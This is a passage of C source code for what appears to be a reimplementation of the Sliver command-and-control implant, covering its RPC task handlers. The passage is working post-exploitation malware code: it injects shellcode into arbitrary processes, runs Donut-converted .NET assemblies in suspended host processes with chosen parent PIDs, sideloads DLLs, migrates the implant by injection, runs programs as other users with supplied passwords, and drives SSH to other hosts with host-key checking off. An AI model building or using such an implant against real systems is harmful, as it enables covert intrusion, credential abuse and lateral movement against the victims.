                               char *password, size_t wcap, int *hide_window, int *net_only) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  program[0] = 0;
  args[0] = 0;
  domain[0] = 0;
  password[0] = 0;
  *hide_window = 0;
  *net_only = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    char *dst = NULL;
    size_t cap = 0;
    size_t n = 0;
    const uint8_t *bytes = NULL;
    uint64_t v = 0;
    if (wire == 0) {
      if (sliver_reader_varint(&r, &v) != 0) {
        return -1;
      }
      if (field == 6) {
        *hide_window = (int)(v & 1u);
      } else if (field == 7) {
        *net_only = (int)(v & 1u);
      }
      continue;
    }
    switch (field) {
      case 1: dst = user; cap = ucap; break;
      case 2: dst = program; cap = pcap; break;
      case 3: dst = args; cap = acap; break;
      case 4: dst = domain; cap = dcap; break;
      case 5: dst = password; cap = wcap; break;
      default: break;
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return -1;
      }
      continue;
    }
    if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
      return -1;
    }
    if (n >= cap) {
      n = cap - 1;
    }
    memcpy(dst, bytes, n);
    dst[n] = 0;
  }
  return rc == 1 ? 0 : -1;
}

static int handle_runas(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  char program[512];
  char args[512];
  char domain[256];
  char password[256];
  int hide_window = 0;
  int net_only = 0;
  char output[4096];
  size_t output_len = 0;

  if (sliver_runas_decode(req->data, req->data_len, user, sizeof(user), program, sizeof(program),
                          args, sizeof(args), domain, sizeof(domain), password, sizeof(password),
                          &hide_window, &net_only) != 0 ||
      user[0] == 0 || program[0] == 0) {
    return sliver_empty_response_encode(out, "runas: Username and ProcessName are required");
  }
  if (sliver_run_as(user, password, domain, program, args, hide_window, net_only, output,
                    sizeof(output), &output_len) != 0) {
    char err[256];
    (void)snprintf(err, sizeof(err), "runas: could not start '%.120s' as '%.80s'", program, user);
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: runas %s ok (%u bytes of output)", user, (unsigned)output_len);
  if (sliver_buf_put_string(out, 1, output) != 0) {
    return -1;
  }
  return sliver_buf_put_bytes(out, 9, NULL, 0) == 0 ? 0 : 0; /* Response{} stays empty */
}

/* TaskReq { Encoder=1, RWXPages=2, Pid=3, Data=4 } -> run shellcode inside Pid. */
static int handle_task(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;
  char encoder[32];
  int rwx_pages = 0;
  uint32_t pid = 0;
  const unsigned char *data = NULL;
  size_t data_len = 0;

  encoder[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    uint64_t v = 0;
    if (field == 4 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "task: malformed payload");
      }
      continue;
    }
    if (wire == 2) {
      if (field == 1) {
        size_t n = 0;
        const uint8_t *bytes = NULL;
        if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
          return sliver_empty_response_encode(out, "task: malformed encoder");
        }
        if (n >= sizeof(encoder)) {
          n = sizeof(encoder) - 1;
        }
        memcpy(encoder, bytes, n);
        encoder[n] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "task: malformed request");
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      return sliver_empty_response_encode(out, "task: malformed request");
    }
    if (field == 2) {
      rwx_pages = (int)(v & 1u);
    } else if (field == 3) {
      pid = (uint32_t)v;
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "task: Data is required");
  }
  {
    unsigned char *plain = NULL;
    size_t plain_len = 0;
    const unsigned char *payload = data;
    size_t payload_len = data_len;
    char err[192];

    /* "gzip" is what the msf path sends; anything else is taken as raw shellcode. */
    if (strcmp(encoder, "gzip") == 0) {
      if (sliver_gzip_decompress(data, data_len, &plain, &plain_len, 8u * 1024u * 1024u) != 0) {
        return sliver_empty_response_encode(out, "task: gzip payload could not be decompressed");
      }
      payload = plain;
      payload_len = plain_len;
    }
    if (pid == 0) {
      /* Pid == 0: run in the implant itself (Go taskHandler -> taskrunner.LocalTask). */
      if (sliver_local_shellcode(payload, payload_len, rwx_pages) != 0) {
        free(plain);
        return sliver_empty_response_encode(out, "task: local shellcode execution failed");
      }
    } else if (sliver_inject_shellcode(pid, payload, payload_len, rwx_pages) != 0) {
      free(plain);
      (void)snprintf(err, sizeof(err), "task: injection into pid %u failed", (unsigned)pid);
      return sliver_empty_response_encode(out, err);
    }
    free(plain);
  }
  LOG_DEBUG("rpc: task %u bytes pid %u (rwx=%d)", (unsigned)data_len, (unsigned)pid, rwx_pages);
  return sliver_empty_response_encode(out, NULL);
}


/* --- v0.22 W3: execute-assembly (34 -> 36) and sideload (38 -> 39) ------
 *
 * Both are deliberately "out of process": write the payload to a temp file and drive a host
 * binary that already knows how to load it (PowerShell for a .NET assembly, rundll32 for a
 * DLL export). Hosting the CLR inside the implant is the SLIVER_ENABLE_INPROC_CLR build
 * (W6), and this keeps the default artifact small enough for its budget.
 */

/* Shared "usable temp directory" rule for the process-spawning handlers (payload files and
 * SSH keys). Kept next to the handlers because it must not pull in <windows.h>.
 */


/* InvokeExecuteAssemblyReq { Data=1, process=2, PPid=10, ProcessArgs=11 } */
/* InvokeExecuteAssemblyReq { Data(1)=Donut shellcode from the server, Process(2), PPid(10),
 * ProcessArgs(11) }. The server (server/rpc/rpc-tasks.go ExecuteAssembly) converts the .NET
 * assembly with Donut and sends the shellcode, so the implant side is the same as SpawnDll:
 * spawn the host suspended (Process, ProcessArgs, PPid), write the payload, run a remote
 * thread at the payload start, wait for it, terminate the host and return its stdout+stderr
 * in ExecuteAssembly.Output(1). */
static int run_executeassembly_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char process[256];
  char process_args[512];
  size_t pargs_len = 0;
  uint32_t ppid = 0;
  sliver_reader_t r;
  uint32_t field, wire;
  sliver_buf_t captured;
  sliver_buf_t errbuf;
  sliver_sideload_req_t sreq;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;

  process[0] = 0;
  process_args[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed Data");
      }
      continue;
    }
    if (wire == 2) {
      const uint8_t *bytes = NULL;
      size_t n = 0;
      if ((field == 2 || field == 11) && sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      if (field == 2) {
        if (n >= sizeof(process)) n = sizeof(process) - 1;
        memcpy(process, bytes, n);
        process[n] = 0;
        continue;
      }
      if (field == 11) {
        if (pargs_len > 0 && pargs_len + 1 < sizeof(process_args)) {
          process_args[pargs_len++] = ' ';
        }
        if (n >= sizeof(process_args) - pargs_len) {
          n = sizeof(process_args) > pargs_len + 1 ? sizeof(process_args) - pargs_len - 1 : 0;
        }
        if (n > 0) {
          memcpy(process_args + pargs_len, bytes, n);
          pargs_len += n;
        }
        process_args[pargs_len] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      continue;
    }
    if (wire == 0) {
      uint64_t v = 0;
      if (sliver_reader_varint(&r, &v) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      if (field == 10) {
        ppid = (uint32_t)v;
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "execute-assembly: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "execute-assembly: Data is required");
  }
  if (process[0] == 0) {
    return sliver_empty_response_encode(out, "execute-assembly: Process is required");
  }
  memset(&sreq, 0, sizeof(sreq));
  sreq.process_name = process;
  sreq.process_args = process_args;
  sreq.args = "";
  sreq.ppid = ppid;
  sreq.kill = 1; /* ExecuteAssembly always waits for the thread and kills the host */
  sreq.offset = 0;
  sreq.data = data;
  sreq.data_len = data_len;
  sliver_buf_init(&captured);
  sliver_buf_init(&errbuf);
  rc = sliver_spawndll_run(&sreq, &captured, &errbuf, &pid, &status);
  if (rc == SLIVER_SIDELOAD_UNSUPPORTED) {
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(out, "execute-assembly: not implemented on this platform");
  }
  if (rc != SLIVER_SIDELOAD_OK || errbuf.len > 0) {
    char msg[512];
    size_t n = errbuf.len < sizeof(msg) - 1 ? errbuf.len : sizeof(msg) - 1;
    if (n > 0) {
      memcpy(msg, errbuf.data, n);
    }
    msg[n] = 0;
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(
        out, n > 0 ? msg : "execute-assembly: could not start the .NET host");
  }
  LOG_DEBUG("rpc: execute-assembly ran in pid %u (status %u, %u bytes)", (unsigned)pid,
            (unsigned)status, (unsigned)captured.len);
  if (captured.len > 0) {
    (void)sliver_buf_put_bytes(out, 1, captured.data, captured.len);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&errbuf);
  return 0;
}

typedef struct {
  uint8_t *data;
  size_t len;
  int64_t envelope_id;
} execassembly_job_t;

static void execassembly_worker(void *arg) {
  execassembly_job_t *job = (execassembly_job_t *)arg;
  sliver_envelope_t req;
  sliver_buf_t out;

  memset(&req, 0, sizeof(req));
  req.id = job->envelope_id;
  req.data = job->data;
  req.data_len = job->len;
  sliver_buf_init(&out);
  if (run_executeassembly_command(&req, &out) != 0) {
    sliver_buf_free(&out);
    sliver_buf_init(&out);
    (void)sliver_empty_response_encode(&out, "execute-assembly: failed to encode the response");
  }
  (void)sliver_rpc_send_async((uint64_t)job->envelope_id, SLIVER_MSG_EXECUTE_ASSEMBLY, out.data,
                              out.len);
  sliver_buf_free(&out);
  free(job->data);
  free(job);
}

static int handle_execute_assembly(const sliver_envelope_t *req, sliver_buf_t *out) {
  execassembly_job_t *job = (execassembly_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *thread;

  (void)out;
  if (job == NULL) {
    return -1;
  }
  if (req->data_len > 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(execassembly_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers with the request envelope id */
}


/* SideloadReq { Data=1, ProcessName=2, Args=3, EntryPoint=4, Kill=5, isDLL=6 } */
static int run_sideload_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char entry[128];
  char process_name[256];
  char args[512];
  char process_args[512];
  size_t args_len = 0;
  size_t pargs_len = 0;
  uint32_t ppid = 0;
  int kill = 0;
  sliver_reader_t r;
  uint32_t field, wire;
  sliver_buf_t captured;
  sliver_buf_t errbuf;
  sliver_sideload_req_t sreq;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;

  entry[0] = 0;
  process_name[0] = 0;
  args[0] = 0;
  process_args[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed Data");
      }
      continue;
    }
    if (wire == 2) {
      const uint8_t *bytes = NULL;
      size_t n = 0;
      if ((field == 2 || field == 3 || field == 4 || field == 11) &&
          sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed request");
      }
      if (field == 2) {
        if (n >= sizeof(process_name)) n = sizeof(process_name) - 1;
        memcpy(process_name, bytes, n);
        process_name[n] = 0;
        continue;
      }
      if (field == 4) {
        if (n >= sizeof(entry)) n = sizeof(entry) - 1;
        memcpy(entry, bytes, n);
        entry[n] = 0;
        continue;
      }
      if (field == 3 || field == 11) {
        /* Repeated strings: join with a single space, like strings.Join(args, " "). */
        char *dst = field == 3 ? args : process_args;
        size_t cap = field == 3 ? sizeof(args) : sizeof(process_args);
        size_t *used = field == 3 ? &args_len : &pargs_len;
        if (*used > 0 && *used + 1 < cap) {
          dst[(*used)++] = ' ';
        }
        if (n >= cap - *used) n = cap > *used + 1 ? cap - *used - 1 : 0;
        if (n > 0) {
          memcpy(dst + *used, bytes, n);
          *used += n;
        }
        dst[*used] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed request");
      }
      continue;
    }
    if (wire == 0) {
      uint64_t v = 0;
      if (sliver_reader_varint(&r, &v) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed request");
      }
      if (field == 5) {
        kill = v != 0;
      } else if (field == 10) {
        ppid = (uint32_t)v;
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "sideload: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "sideload: Data is required");
  }
  if (process_name[0] == 0) {
    return sliver_empty_response_encode(out, "sideload: ProcessName is required");
  }
  memset(&sreq, 0, sizeof(sreq));
  sreq.process_name = process_name;
  sreq.process_args = process_args;
  sreq.args = args;
  sreq.entry = entry;
  sreq.ppid = ppid;
  sreq.kill = kill;
  sreq.data = data;
  sreq.data_len = data_len;
  sliver_buf_init(&captured);
  sliver_buf_init(&errbuf);
  rc = sliver_sideload_run(&sreq, &captured, &errbuf, &pid, &status);
  if (rc == SLIVER_SIDELOAD_UNSUPPORTED) {
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(out, "sideload: not implemented on this platform");
  }
  if (rc != SLIVER_SIDELOAD_OK || errbuf.len > 0) {
    /* POSIX reference: a non-empty stderr is the error (stdout is dropped). */
    char msg[512];
    size_t n = errbuf.len < sizeof(msg) - 1 ? errbuf.len : sizeof(msg) - 1;
    if (n > 0) {
      memcpy(msg, errbuf.data, n);
    }
    msg[n] = 0;
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(
        out, n > 0 ? msg : "sideload: failed to start the host process");
  }
  LOG_DEBUG("rpc: sideload ran in pid %u (status %u, %u bytes)", (unsigned)pid, (unsigned)status,
            (unsigned)captured.len);
  if (captured.len > 0) {
    (void)sliver_buf_put_bytes(out, 1, captured.data, captured.len);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&errbuf);
  return 0;
}

/* Sideload waits for the host process (Linux) or the payload thread (Windows); running that on the
 * session read loop would stall the heartbeat, so it goes on a worker thread like ssh/execute. */
typedef struct {
  uint8_t *data;
  size_t len;
  int64_t envelope_id;
} sideload_job_t;

static void sideload_worker(void *arg) {
  sideload_job_t *job = (sideload_job_t *)arg;
  sliver_envelope_t req;
  sliver_buf_t out;

  memset(&req, 0, sizeof(req));
  req.id = job->envelope_id;
  req.data = job->data;
  req.data_len = job->len;
  sliver_buf_init(&out);
  if (run_sideload_command(&req, &out) != 0) {
    sliver_buf_free(&out);
    sliver_buf_init(&out);
    (void)sliver_empty_response_encode(&out, "sideload: failed to encode the response");
  }
  (void)sliver_rpc_send_async((uint64_t)job->envelope_id, SLIVER_MSG_SIDELOAD, out.data, out.len);
  sliver_buf_free(&out);
  free(job->data);
  free(job);
}

static int handle_sideload(const sliver_envelope_t *req, sliver_buf_t *out) {
  sideload_job_t *job = (sideload_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *thread;

  (void)out;
  if (job == NULL) {
    return -1;
  }
  if (req->data_len > 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(sideload_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers with the request envelope id */
}

/* --- v0.22 W4: migrate (InvokeMigrateReq 37 -> Migrate 37) --------------
 *
 * The operator supplies the payload (Data) and the target (Pid or ProcName). The implant
 * injects it and reports success; it deliberately does NOT terminate itself. Killing the
 * old process before the new session is confirmed would drop the only link we have, and the
 * reference behaviour (old session replaced by the new one) is the server's decision - it
 * can kill the old session once the new one registers. Documented in 48-plan §G1.
 */
/* Case-insensitive substring match for process names: the OS reports them in whatever case it
 * likes, and the operator's ProcName should not have to match exactly. */
static int migrate_name_matches(const char *candidate, const char *name) {
  size_t i = 0;
  if (candidate == NULL || name == NULL) {
    return 0;
  }
  /* Reference: strings.EqualFold(proc.Executable(), migrateReq.ProcName) - exact, case-insensitive. */
  for (;;) {
    char a = candidate[i];
    char b = name[i];
    if (a >= 'A' && a <= 'Z') {
      a = (char)(a - 'A' + 'a');
    }
    if (b >= 'A' && b <= 'Z') {
      b = (char)(b - 'A' + 'a');
    }
    if (a != b) {
      return 0;
    }
    if (a == 0) {
      return 1;
    }
    ++i;
  }
}

static int handle_migrate(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  uint32_t pid = 0;
  char proc_name[256];
  const unsigned char *data = NULL;
  size_t data_len = 0;

  proc_name[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    if (field == 2 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "migrate: malformed Data");
      }
      continue;
    }
    if (field == 3 && wire == 2) {
      /* ProcName(3): the operator named the target instead of giving a pid. */
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "migrate: malformed ProcName");
      }
      if (n >= sizeof(proc_name)) {
        n = sizeof(proc_name) - 1;
      }
      memcpy(proc_name, bytes, n);
      proc_name[n] = 0;
      continue;
    }
    if (wire != 0) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "migrate: malformed request");
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      return sliver_empty_response_encode(out, "migrate: malformed request");
    }
    if (field == 1) {
      pid = (uint32_t)v;
    }
  }
  if (pid == 0 && proc_name[0] != 0) {
    /* Resolve the name the same way `ps` learns its list: case-insensitive substring, first hit
     * wins. An unknown name is an error - silently doing nothing is what this used to do. */
    sliver_proc_t *procs = NULL;
    size_t count = 0;
    size_t i;
    if (sliver_proc_list(1, &procs, &count) != 0) {
      return sliver_empty_response_encode(out, "migrate: cannot enumerate processes");
    }
    for (i = 0; i < count; ++i) {
      const char *candidate = procs[i].exe;
      if (candidate != NULL && candidate[0] != 0 && migrate_name_matches(candidate, proc_name)) {
        pid = procs[i].pid;
        break;
      }
    }
    sliver_proc_free(procs);
  }
  if (pid == 0) {
    /* Reference: Migrate{Success=false, Response=&Response{}} - no Err text when neither Pid nor a
     * matching ProcName was found. */
    return sliver_empty_response_encode(out, NULL);
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "migrate: Data is required");
  }
  {
    int injected = sliver_migrate_inject(pid, data, data_len);
    if (injected == 0) {
      return sliver_empty_response_encode(out, "migrate: not implemented on this platform");
    }
    if (injected < 0) {
      char err[160];
      (void)snprintf(err, sizeof(err), "migrate: injection into pid %u failed", (unsigned)pid);
      return sliver_empty_response_encode(out, err);
    }
  }
  LOG_DEBUG("rpc: migrate injected %u bytes into pid %u (old session left running)",
            (unsigned)data_len, (unsigned)pid);
  if (sliver_buf_put_uint32(out, 1, 1) != 0) { /* Success = true */
    return -1;
  }
  return sliver_buf_put_uint32(out, 2, pid);
}









/* --- v0.22 W6: SSHCommand (86 -> 86) ------------------------------------
 *
 * The implant does not embed an SSH stack: it drives the system `ssh` (Windows 10+ ships one,
 * POSIX always has one), which keeps the artifact small and behaves exactly like the
 * operator's own client. A password cannot be fed to ssh non-interactively without
 * `sshpass`, so that combination is refused with an explanation instead of hanging on a
 * prompt; key material is written to a temp file and passed with -i.
 */
static int run_ssh_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  char user[128];
  char host[256];
  char command[1024];
  char password[256];
  const unsigned char *key = NULL;
  size_t key_len = 0;
  uint32_t port = 22;
  char target[420];
  char key_path[512];
  char dir[512];
  char script[512];
  const char *argv[16];
  size_t argc = 0;
  sliver_buf_t captured;
  sliver_buf_t stderr_buf;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;

  user[0] = 0;
  host[0] = 0;
  command[0] = 0;
  password[0] = 0;
  key_path[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    char *dst = NULL;
    size_t cap = 0;
    if (field == 6 && wire == 2) {
      if (sliver_reader_bytes(&r, &key, &key_len) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed PrivKey");
      }
      continue;
    }
    if (wire == 2) {
      switch (field) {
        case 1: dst = user; cap = sizeof(user); break;
        case 2: dst = host; cap = sizeof(host); break;
        case 4: dst = command; cap = sizeof(command); break;
        case 5: dst = password; cap = sizeof(password); break;
        default: break;
      }
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed request");
      }
      continue;
    }
    {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed request");
      }
      if (n >= cap) {
        n = cap - 1;
      }
      memcpy(dst, bytes, n);
      dst[n] = 0;
    }
    (void)v;
    (void)port;
  }
  /* Port arrives as a varint, so it is read in a second, tiny pass over the same buffer:
   * keeping one parser keeps the field handling in one place. */
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    if (wire != 0) {
      if (sliver_reader_skip(&r, wire) != 0) {
        break;
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      break;
    }
    if (field == 3 && v > 0 && v < 65536) {
      port = (uint32_t)v;
    }
  }
  if (host[0] == 0 || command[0] == 0) {
    return sliver_empty_response_encode(out, "ssh: Hostname and Command are required");
  }
  if (password[0] != 0 && key_len == 0) {
    return sliver_empty_response_encode(
        out, "ssh: password authentication needs sshpass, which this implant does not bundle; "
             "use PrivKey instead");
  }
  if (!sliver_temp_dir(dir, sizeof(dir)) ||
      snprintf(key_path, sizeof(key_path), "%s/sl-ssh-%u.key", dir, (unsigned)sliver_now_ms()) >=
          (int)sizeof(key_path)) {
    return sliver_empty_response_encode(out, "ssh: no usable temp directory");
  }
  if (key_len > 0) {
    FILE *kf = fopen(key_path, "wb");
    if (kf == NULL) {
      return sliver_empty_response_encode(out, "ssh: cannot write the private key");
    }
    if (fwrite(key, 1, key_len, kf) != key_len) {
      (void)fclose(kf);
      (void)remove(key_path);
      return sliver_empty_response_encode(out, "ssh: short write of the private key");
    }
    (void)fclose(kf);
    /* OpenSSH refuses a private key readable by others ("UNPROTECTED PRIVATE KEY FILE"); on POSIX the
     * temp file inherits the umask (0664 here), so tighten it to 0600 before launching ssh. */
    (void)sliver_fs_chmod(key_path, "0600", 0);
  }
  (void)snprintf(target, sizeof(target), "%s%s%s", user[0] != 0 ? user : "root",
                 user[0] != 0 ? "@" : "@", host);
  (void)snprintf(script, sizeof(script), "%u", (unsigned)port);

  argv[argc++] = "-o";
  argv[argc++] = "StrictHostKeyChecking=no";
  argv[argc++] = "-o";
  argv[argc++] = "BatchMode=yes";
  argv[argc++] = "-p";
  argv[argc++] = script;
  if (key_len > 0) {
    argv[argc++] = "-i";
    argv[argc++] = key_path;
  }
  argv[argc++] = target;
  argv[argc++] = command;
  argv[argc] = NULL;

  sliver_buf_init(&captured);
  sliver_buf_init(&stderr_buf);
  /* Which ssh binary to run is the only platform difference here; it lives in
   * src/platform/<os>/ssh.c so this handler stays platform-neutral. */
  rc = sliver_ssh_exec(argv, argc, &captured, &stderr_buf, &pid, &status);
  if (key_len > 0) {
    (void)remove(key_path);
  }
  if (rc != 0) {
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return sliver_empty_response_encode(out, "ssh: could not start the ssh client");
  }
  LOG_DEBUG("rpc: ssh %s exit %u (%u/%u bytes)", target, (unsigned)status,
            (unsigned)captured.len, (unsigned)stderr_buf.len);
  if (captured.len > 0) {
    /* proc_exec's capture buffer is not NUL-terminated; put_string would call strlen on it. */
    (void)sliver_buf_put_bytes(out, 1, captured.data, captured.len);
  }
  if (stderr_buf.len > 0) {
    (void)sliver_buf_put_bytes(out, 2, stderr_buf.data, stderr_buf.len);
  }
  if (rc == 0 && captured.len == 0 && status != 0 && stderr_buf.len > 0) {
    /* The console's PrintSSHCmd only prints StdErr when StdOut is non-empty, so a failed ssh looked like
     * an empty reply. Surface the stderr text as Response.Err too. */
    char errmsg[240];
    size_t n = stderr_buf.len < sizeof(errmsg) - 1 ? stderr_buf.len : sizeof(errmsg) - 1;
    memcpy(errmsg, stderr_buf.data, n);
    errmsg[n] = 0;
    (void)sliver_empty_response_encode(out, errmsg);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&stderr_buf);
  return 0;
}

/* ssh runs sliver_proc_exec synchronously for up to 60 s (win32/exec.c). Doing that on the session read
 * loop stalled the heartbeat and the server dropped the session (#79, same class as runas #77). Hand the
 * work to a worker thread, like execute does: handle_ssh_command returns -2 (no immediate reply) and the
 * worker answers with the request envelope id through sliver_rpc_send_async. */
typedef struct {
  uint8_t *data;
  size_t len;
  int64_t envelope_id;
} ssh_job_t;

static void ssh_worker(void *arg) {
  ssh_job_t *job = (ssh_job_t *)arg;
  sliver_envelope_t req;
  sliver_buf_t out;

  memset(&req, 0, sizeof(req));
  req.id = job->envelope_id;
  req.data = job->data;
  req.data_len = job->len;
  sliver_buf_init(&out);
  if (run_ssh_command(&req, &out) != 0) {
    sliver_buf_free(&out);
    sliver_buf_init(&out);
    (void)sliver_empty_response_encode(&out, "ssh: failed to encode the response");
  }
  (void)sliver_rpc_send_async((uint64_t)job->envelope_id, SLIVER_MSG_SSH_COMMAND_REQ, out.data,
                              out.len);
  sliver_buf_free(&out);
  free(job->data);
  free(job);
}

static int handle_ssh_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  ssh_job_t *job = (ssh_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *thread;

  (void)out;
  if (job == NULL) {
    return -1;
  }
  if (req->data_len > 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(ssh_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers with the request envelope id */
}

static int run_spawndll_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char process_name[256];
  char args[512];
  char process_args[512];
  size_t args_len = 0;
  size_t pargs_len = 0;
  uint32_t ppid = 0;
  uint32_t offset = 0;
  int kill = 0;
  sliver_reader_t r;
  uint32_t field, wire;
  sliver_buf_t captured;
  sliver_buf_t errbuf;
  sliver_sideload_req_t sreq;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;

  process_name[0] = 0;
  args[0] = 0;
  process_args[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "spawndll: malformed Data");
      }
      continue;
    }
    if (wire == 2) {
      const uint8_t *bytes = NULL;
      size_t n = 0;
      if ((field == 2 || field == 4 || field == 11) &&
          sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "spawndll: malformed request");
      }
      if (field == 2) {
        if (n >= sizeof(process_name)) n = sizeof(process_name) - 1;
        memcpy(process_name, bytes, n);
        process_name[n] = 0;
        continue;
      }
      if (field == 4 || field == 11) {
        char *dst = field == 4 ? args : process_args;
        size_t cap = field == 4 ? sizeof(args) : sizeof(process_args);
        size_t *used = field == 4 ? &args_len : &pargs_len;
        if (*used > 0 && *used + 1 < cap) {
          dst[(*used)++] = ' ';
        }
        if (n >= cap - *used) n = cap > *used + 1 ? cap - *used - 1 : 0;
        if (n > 0) {
          memcpy(dst + *used, bytes, n);
          *used += n;
        }
        dst[*used] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "spawndll: malformed request");
      }
      continue;
    }
    if (wire == 0) {
      uint64_t v = 0;
      if (sliver_reader_varint(&r, &v) != 0) {
        return sliver_empty_response_encode(out, "spawndll: malformed request");
      }
      if (field == 3) {
        offset = (uint32_t)v;
      } else if (field == 5) {
        kill = v != 0;
      } else if (field == 10) {
        ppid = (uint32_t)v;
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
